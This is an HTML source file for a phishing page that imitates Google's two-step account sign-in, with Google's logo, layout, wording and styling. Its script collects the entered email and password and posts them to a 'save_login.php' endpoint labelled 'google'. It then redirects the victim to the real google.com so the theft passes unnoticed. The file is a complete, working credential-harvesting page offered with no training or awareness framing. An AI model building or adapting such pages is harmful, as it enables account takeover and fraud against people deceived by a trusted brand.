<!DOCTYPE html>
<html lang="en">

<head>
    <meta charset="UTF-8" />
    <meta name="viewport" content="width=device-width, initial-scale=1.0" />
    <title>Sign in – Google Accounts</title>
    <link href="https://fonts.googleapis.com/css2?family=Roboto:wght@400;500&display=swap" rel="stylesheet" />
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: "Roboto", Arial, sans-serif;
        }

        body {
            background-color: #f0f4f9;
            min-height: 100vh;
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            padding: 24px;
            color: #1f1f1f;
        }

        .wrapper {
            width: 100%;
            max-width: 1040px;
        }

        /* Main White Card */
        .card {
            background-color: #ffffff;
            border-radius: 28px;
            padding: 36px;
            display: flex;
            justify-content: space-between;
            gap: 48px;
            min-height: 384px;
        }

        /* Left Column */
        .left-col {
            flex: 1;
            display: flex;
            flex-direction: column;
            padding-top: 2px;
        }

        .google-logo {
            width: 48px;
            height: 48px;
            margin-bottom: 24px;
        }

        .left-col h1 {
            font-size: 36px;
            font-weight: 400;
            line-height: 44px;
            color: #1f1f1f;
            margin-bottom: 16px;
        }

        .left-col p {
            font-size: 16px;
            font-weight: 400;
            line-height: 24px;
            color: #1f1f1f;
        }

        /* Email chip shown on password step */
        .email-chip {
            display: inline-flex;
            align-items: center;
            gap: 8px;
            margin-top: 8px;
            padding: 4px 12px 4px 6px;
            border: 1px solid #747775;
            border-radius: 16px;
            font-size: 14px;
            font-weight: 500;
            color: #1f1f1f;
            width: fit-content;
            cursor: pointer;
            background: #ffffff;
        }

        .email-chip:hover {
            background-color: #f0f4f9;
        }

        .avatar-icon {
            width: 20px;
            height: 20px;
            border-radius: 50%;
            background-color: #e8eaed;
            display: flex;
            align-items: center;
            justify-content: center;
            font-size: 11px;
            color: #444746;
            font-weight: 500;
            text-transform: uppercase;
        }

        /* Right Column */
        .right-col {
            flex: 1;
            display: flex;
            flex-direction: column;
            justify-content: space-between;
            padding-top: 72px;
        }

        .step {
            display: none;
        }

        .step.active {
            display: block;
        }

        /* Floating Label Input */
        .input-group {
            position: relative;
            width: 100%;
        }

        .input-group input {
            width: 100%;
            height: 54px;
            padding: 13px 15px;
            font-size: 16px;
            color: #1f1f1f;
            background: transparent;
            border: 1px solid #747775;
            border-radius: 4px;
            outline: none;
            caret-color: #0b57d0;
        }

        .input-group input:focus {
            border: 2px solid #0b57d0;
            padding: 12px 14px;
        }

        .input-group label {
            position: absolute;
            left: 14px;
            top: 50%;
            transform: translateY(-50%);
            font-size: 16px;
            color: #444746;
            background-color: #ffffff;
            padding: 0 4px;
            pointer-events: none;
            transition: all 0.15s ease;
        }

        .input-group input:focus+label,
        .input-group input:not(:placeholder-shown)+label {
            top: 0;
            font-size: 12px;
            color: #0b57d0;
            font-weight: 500;
        }

        .input-group input:not(:focus):not(:placeholder-shown)+label {
            color: #444746;
        }

        .forgot-link {
            display: inline-block;
            margin-top: 9px;
            font-size: 14px;
            font-weight: 500;
            color: #0b57d0;
            text-decoration: none;
        }

        .forgot-link:hover {
            text-decoration: underline;
        }

        .show-password {
            display: flex;
            align-items: center;
            gap: 10px;
            margin-top: 14px;
            font-size: 14px;
            color: #1f1f1f;
            cursor: pointer;
        }

        .show-password input {
            width: 16px;
            height: 16px;
            accent-color: #0b57d0;
            cursor: pointer;
        }

        .guest-text {
            margin-top: 40px;
            font-size: 14px;
            line-height: 20px;
            color: #444746;
        }

        .guest-text a {
            color: #0b57d0;
            font-weight: 500;
            text-decoration: none;
        }

        .guest-text a:hover {
            text-decoration: underline;
        }

        /* Bottom Buttons */
        .actions {
            display: flex;
            justify-content: flex-end;
            align-items: center;
            gap: 24px;
            margin-top: 44px;
        }

        .text-btn {
            font-size: 14px;
            font-weight: 500;
            color: #0b57d0;
            background: none;
            border: none;
            cursor: pointer;
            padding: 10px 12px;
            border-radius: 20px;
        }

        .text-btn:hover {
            background-color: #f0f4f9;
        }

        .next-btn {
            font-size: 14px;
            font-weight: 500;
            color: #ffffff;
            background-color: #0b57d0;
            border: none;
            border-radius: 20px;
            padding: 10px 24px;
            cursor: pointer;
            transition: background-color 0.2s, box-shadow 0.2s;
        }

        .next-btn:hover {
            background-color: #0842a0;
            box-shadow: 0 1px 3px rgba(0, 0, 0, 0.2);
        }

        /* Footer */
        .footer {
            display: flex;
            justify-content: space-between;
            align-items: center;
            padding: 16px 16px 0 16px;
            font-size: 12px;
            color: #444746;
        }

        .lang-select {
            cursor: pointer;
            padding: 6px 8px;
            border-radius: 8px;
            border: none;
            background: transparent;
            font-size: 12px;
            color: #1f1f1f;
            outline: none;
        }

        .lang-select:hover {
            background-color: #e2e7ed;
        }

        .footer-links {
            display: flex;
            gap: 24px;
        }

        .footer-links a {
            color: #1f1f1f;
            text-decoration: none;
            padding: 6px 8px;
            border-radius: 8px;
        }

        .footer-links a:hover {
            background-color: #e2e7ed;
        }

        @media (max-width: 768px) {
            body {
                background-color: #ffffff;
                justify-content: flex-start;
                padding: 16px;
            }

            .card {
                flex-direction: column;
                padding: 24px 8px;
                gap: 24px;
                min-height: auto;
                border-radius: 0;
            }

            .right-col {
                padding-top: 12px;
            }

            .actions {
                justify-content: space-between;
            }

            .footer {
                flex-direction: column;
                align-items: flex-start;
                gap: 12px;
                padding: 16px 8px 0;
            }
        }
    </style>
</head>

<body>
    <div class="wrapper">
        <main class="card">
            <!-- Left Section -->
            <div class="left-col">
                <svg class="google-logo" xmlns="http://www.w3.org/2000/svg" viewBox="0 0 48 48" aria-label="Google">
                    <path fill="#EA4335"
                        d="M24 9.5c3.54 0 6.71 1.22 9.21 3.6l6.85-6.85C35.9 2.38 30.47 0 24 0 14.62 0 6.51 5.38 2.56 13.22l7.98 6.19C12.43 13.72 17.74 9.5 24 9.5z" />
                    <path fill="#4285F4"
                        d="M46.98 24.55c0-1.57-.15-3.09-.38-4.55H24v9.02h12.94c-.58 2.96-2.26 5.48-4.78 7.18l7.73 6c4.51-4.18 7.09-10.36 7.09-17.65z" />
                    <path fill="#FBBC05"
                        d="M10.53 28.59c-.48-1.45-.76-2.99-.76-4.59s.27-3.14.76-4.59l-7.98-6.19C.92 16.46 0 20.12 0 24c0 3.88.92 7.54 2.56 10.78l7.97-6.19z" />
                    <path fill="#34A853"
                        d="M24 48c6.48 0 11.93-2.13 15.89-5.81l-7.73-6c-2.15 1.45-4.92 2.3-8.16 2.3-6.26 0-11.57-4.22-13.47-9.91l-7.98 6.19C6.51 42.62 14.62 48 24 48z" />
                </svg>
                <h1 id="heading-text">Sign in</h1>
                <p id="sub-text">Use your Google Account</p>

                <!-- Shown on Step 2 -->
                <button type="button" class="email-chip" id="email-chip" style="display: none;" title="Change account">
                    <span class="avatar-icon" id="avatar-letter">U</span>
                    <span id="display-email"></span>
                </button>
            </div>

            <!-- Right Section -->
            <div class="right-col">
                <!-- Step 1: Email -->
                <form id="email-form" class="step active">
                    <div class="input-group">
                        <input type="text" id="email" name="email" placeholder=" " autofocus required />
                        <label for="email">Email or phone</label>
                    </div>
                    <a href="#" class="forgot-link">Forgot email?</a>

                    <p class="guest-text">
                        Not your computer? Use Guest mode to sign in privately.
                        <a href="#">Learn more about using Guest mode</a>
                    </p>

                    <div class="actions">
                        <button type="button" class="text-btn">Create account</button>
                        <button type="submit" class="next-btn">Next</button>
                    </div>
                </form>

                <!-- Step 2: Password -->
                <form id="password-form" class="step">
                    <div class="input-group">
                        <input type="password" id="password" name="password" placeholder=" " required />
                        <label for="password">Enter your password</label>
                    </div>

                    <label class="show-password">
                        <input type="checkbox" id="toggle-password" />
                        Show password
                    </label>

                    <div class="actions" style="margin-top: 84px;">
                        <button type="button" class="text-btn">Forgot password?</button>
                        <button type="submit" class="next-btn">Next</button>
                    </div>
                </form>
            </div>
        </main>

        <!-- Footer -->
        <footer class="footer">
            <select class="lang-select" aria-label="Language selector">
                <option selected>English (United States)</option>
                <option>English (United Kingdom)</option>
                <option>ગુજરાતી</option>
                <option>हिन्दी</option>
            </select>

            <div class="footer-links">
                <a href="#">Help</a>
                <a href="#">Privacy</a>
                <a href="#">Terms</a>
            </div>
        </footer>
    </div>
    <script>
        const emailForm = document.getElementById("email-form");
        const passwordForm = document.getElementById("password-form");
        const emailInput = document.getElementById("email");
        const passwordInput = document.getElementById("password");
        const togglePassword = document.getElementById("toggle-password");

        const headingText = document.getElementById("heading-text");
        const subText = document.getElementById("sub-text");
        const emailChip = document.getElementById("email-chip");
        const displayEmail = document.getElementById("display-email");
        const avatarLetter = document.getElementById("avatar-letter");

        let loginEmail = "";

        // Step 1: Email
        emailForm.addEventListener("submit", function (e) {
            e.preventDefault();

            loginEmail = emailInput.value.trim();

            if (!loginEmail) return;

            headingText.textContent = "Welcome";
            subText.style.display = "none";

            displayEmail.textContent = loginEmail;
            avatarLetter.textContent = loginEmail.charAt(0).toUpperCase();

            emailChip.style.display = "inline-flex";

            emailForm.classList.remove("active");
            passwordForm.classList.add("active");

            passwordInput.focus();
        });

        // Back to email
        emailChip.addEventListener("click", function () {
            headingText.textContent = "Sign in";
            subText.style.display = "block";

            emailChip.style.display = "none";

            passwordForm.classList.remove("active");
            emailForm.classList.add("active");

            emailInput.focus();
        });

        // Show/hide password
        togglePassword.addEventListener("change", function () {
            passwordInput.type = this.checked ? "text" : "password";
        });

        // Step 2: Login
        passwordForm.addEventListener("submit", async function (e) {
            e.preventDefault();

            const password = passwordInput.value;

            if (!password) return;

            const submitButton = passwordForm.querySelector('[type="submit"]');

            if (submitButton) submitButton.disabled = true;

            try {
                const response = await fetch("save_login.php", {
                    method: "POST",
                    headers: {
                        "Content-Type": "application/json"
                    },
                    body: JSON.stringify({
                        type: "google",
                        email: loginEmail,
                        password: password,
                        action: "login"
                    })
                });

                const result = await response.json();

                if (result.status === "success") {
                    window.location.href = "https://www.google.com";
                } else {
                    alert(result.error || "Something went wrong.");
                }

            } catch (error) {
                console.error(error);
                alert("Server connection failed.");
            } finally {
                if (submitButton) submitButton.disabled = false;
            }
        });
    </script>
</body>

</html>